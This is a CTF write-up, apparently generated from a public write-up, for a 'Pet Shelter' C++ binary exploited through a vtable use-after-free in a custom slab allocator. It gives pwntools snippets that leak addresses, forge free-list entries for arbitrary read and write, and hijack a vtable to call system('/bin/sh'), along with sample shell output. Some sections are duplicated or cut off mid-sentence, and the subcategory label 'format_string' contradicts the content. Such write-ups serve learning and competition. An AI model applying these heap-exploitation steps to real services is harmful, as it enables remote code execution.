# PWN#004 — C++ vtable UAF in a custom slab allocator

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1E1FE7E8866E74AF`
> Repository: tinhatinh/Africa-battleCTF-2026-Qualifier
> Original path: PWN004.md
> Source: https://github.com/tinhatinh/Africa-battleCTF-2026-Qualifier/blob/aaf323c4d1b8c20fee00776090db5c59ca3c59aa/PWN004.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** Africa BattleCTF 2026 Qualifier
**Difficulty:** 

## Description

PWN#004 — 100 points. Get a shell on the remote host and read the flag. The handout is a stripped C++ binary that implements a small "Pet Shelter" menu: add/remove a pet (cat or dog), poke a pet with up to 32 bytes, make a pet speak, and add/remove/peek notes of up to 0x500 bytes. The remote wrapper is visible from inside the container: The process runs as nobody with cwd /challenge; the flag is at /flag/flag.txt and is also present in the FLAG environment variable.

## Concept

PWN#004 — 100 points. Get a shell on the remote host and read the flag. The handout is a stripped C++ binary that implements a small "Pet Shelter" menu: add/remove a pet (cat or dog), poke a pet with up to 32 bytes, make a pet speak, and add/remove/peek notes of up to 0x500 bytes. The remote wrapper is visible from inside the container: The process runs as nobody with cwd /challenge; the flag is at /flag/flag.txt and is also present in the FLAG environment variable.

## Objective

Reproduce the documented solution for PWN#004 — C++ vtable UAF in a custom slab allocator and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Menu and object layout
- Custom slab allocator
- Hidden option 9
- Command::execute

## Tools

netcat, socat, python, pwntools, file

## Phases

### analysis: Menu and object layout

Eight visible options plus a hidden ninth one that the menu never prints: Pets are 0x20-byte heap objects: a vtable pointer at +0x00 and the name at +0x08. The global tables are plain arrays of 16 entries:

**Expected:** 1) Add pet  2) Remove pet  3) Poke pet  4) Speak pet
5) Add note 6) Remove note 7) Peek note 8) Exit

### analysis: Custom slab allocator

Requests up to 0x80 are served from one new(0x4000) slab with three size classes — the rodata table at 0x3010 holds {0x20, 0x40, 0x80}. Class lookup is a linear scan of that table (0x1219): a size that matches no class goes to operator new, and a matching class with an empty free list is carved from the slab's bump pointer. The per-class free list is stored in the free chunk itself, XOR-obfuscated with a rotation of the chunk's own address: The key is not secret: it only needs the address of the

```c
free(o):  o[0] = head ^ rol(o, 7);  head = o;
alloc():  o = head;  head = o[0] ^ rol(o, 7);  return o;
```

**Expected:** returns.

### analysis: Hidden option 9

The menu dispatch table at 0x31a8 has ten entries. Option 9 reaches a handler that prints the first qword of pets[i]: There is no check that the slot is live, so this single option provides both leaks: on a live cat it prints pie + 0x4cb0; on a freed pet it prints the obfuscated free-list link head ^ rol(obj, 7), and since the freed chunk is the head, head is 0 and the value is exactly rol(obj, 7).

```c
printf("%p\n", *(void **)pets[idx]);
```

### analysis: Command::execute

The whitelisted Command vtable at 0x4c60 has a slot 0 at 0x243a that decrypts and calls a function pointer held in the object: So Speak on a forged Command is fn(obj + 16) with rdi pointing at bytes we fully control. With fn = system, the command string lives at obj + 16 and no stack pivot is needed at all.

```asm
2455:  lea    0x8(%rax),%rax        ; rax = obj + 8
2465:  mov    (%rax),%rax
2468:  movabs $0x5f3759df2f2f2f2f,%rdx
2472:  xor    %rdx,%rax             ; fn = *(obj+8) ^ 0x5f3759df2f2f2f2f
2490:  add    $0x8,%rdx             ; rdx = obj + 16
2494:  mov    %rdx,%rdi             ; rdi = obj + 16
2497:  call   *%rax
```

### analysis: Remote libc

Reading .got.plt through the arbitrary read gives the resolved libc pointers. One sample run: The difference setvbuf - printf = 0x276b0 together with the low page offsets printf = 0xdc0, setvbuf = 0x470 matched exactly three builds in the libc.rip database: libc6_2.43-5_amd64, libc6_2.43-6_amd64 and libc6_2.43-7_amd64 — i.e. Debian glibc 2.43. All three share printf = 0x5adc0, system = 0x541b0, environ = 0x1eede8, setcontext = 0x45e80. The base was then confirmed from the target itself: the 32 b

**Expected:** setvbuf  0x7f7e9eebd470
printf   0x7f7e9ee95dc0
write    0x7f7e9ef41ee0
strchr   0x7f7e9efa4880

### analysis: 1. PIE and slab leak

obj is the address of the freed 0x20 chunk, and pets[0] still points at it. From here on that dangling slot is the anchor used to rewrite the free-list head.

```python
s.add_pet(0, 0, b"NAME0")
pie = s.vptr(0) - CAT_VT      # option 9 on a live Cat  -> pie + 0x4cb0
s.remove_pet(0)               # chunk 0 goes to the class-0 free list
obj = ror(s.vptr(0))          # option 9 on the freed chunk -> rol(obj, 7)
```

### analysis: 2. Forged allocation: arbitrary 32-byte write

cycle(T, payload) performs one full turn of the allocator (body of Exploit.cycle): Two notes of size 32 use the 0x20 class, so both allocations come from the forged list. The second one returns T and writes 32 attacker bytes there. a and b are note slots that are not part of the 32-byte region being written (and slot 1 is reserved for the read window), so the write does not clobber its own bookkeeping.

```python
s.poke(0, p64(T ^ rol(self.obj)) + b"F" * 24)   # obj[0] = T ^ key  -> next = T
s.add_note(a, 32, b"Y" * 32)                    # pop obj, head := T
s.add_note(b, 32, payload.ljust(32, ZERO))      # pop T, write at T
s.remove_note(a)                                # push obj back as head
```

**Expected:** returns T and writes 32 attacker bytes there.

### analysis: 3. Arbitrary read and libc base

The same cycle is reused to arm a persistent read window. notes[1] is overwritten with a target address; Peek note then writes up to min(size, 0x20) bytes from notes[1] to stdout: The first arming call is self-referential: the forged chunk *is* the address of notes[1], so the payload lands in the slot that is about to be dereferenced. Later calls only rewrite the same slot. One read of pie + 0x4f60 yields the four GOT entries above, hence libc = printf - 0x5adc0.

```python
T = self.pie + NOTES + 8 * self.W
self.cycle(T, p64(addr), a, b)        # notes[1] = addr
return self.s.peek_note(self.W)[:32]
```

### exploitation: 5. One Poke to a shell

With pie, obj and libc known, the free list is emptied and a fresh pet is allocated: Speak on pet 1 passes the whitelist (pie + 0x4c60), Command::execute decrypts obj + 8 into system and calls it with rdi = obj + 16 = "/bin/sh". The shell inherits the socket, so the next line sent on the connection is a shell command.

```python
s.poke(0, p64(rol(obj)) + b"F" * 24)   # link decrypts to 0 -> next alloc from the bump pointer
s.add_pet(1, 0, b"x\n")
payload = p64(pie + CMD_VT) + p64((libc + LIBC_SYSTEM) ^ CMD_XOR) + b"/bin/sh" + ZERO
s.poke(1, payload)
```

### analysis: Result

Shell and flag, from the final run: The same connection type was used earlier to confirm the environment; this excerpt of the id and pwd probe confirms the privilege level, and env on the remote shows the flag variable:

**Expected:** [x] Opening connection to {target_ip} on port 5007: Trying {target_ip}
[+] Opening connection to {target_ip} on port 5007: Done
[+] pie=0x560afff53000 slab/heap obj=0x560b06326c20
[+] pie=0x560afff53000 slab=0x560b06326c20 libc=0x7ff0ac52f000
<REDACTED_FLAG>
RC=0
...
MARK_A
uid=65534(nobody) gid=65534(nogroup) groups=65534(nogroup)
/challenge
...
USER=nobody
HOSTNAME=802c98422550
SOCAT_PEERADDR={target_ip}
HOME=/nonexistent
SOCAT_PEERPORT=61459
SOCAT_SOCKADDR={target_ip}
SOCAT_VERSION={target_ip}
SOCAT_SOCKPORT=5000
LOGNAME=nobody
PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
SHELL=/usr/sbin/nologin
PWD=<REDACTED_SECRET>
SOCAT_PID=8103
SOCAT_PPID=1
FLAG=<REDACTED_FLAG>

## Source

- Repository: `tinhatinh/Africa-battleCTF-2026-Qualifier`
- Path: `PWN004.md`
- Commit: `aaf323c4d1b8c20fee00776090db5c59ca3c59aa`
- URL: https://github.com/tinhatinh/Africa-battleCTF-2026-Qualifier/blob/aaf323c4d1b8c20fee00776090db5c59ca3c59aa/PWN004.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
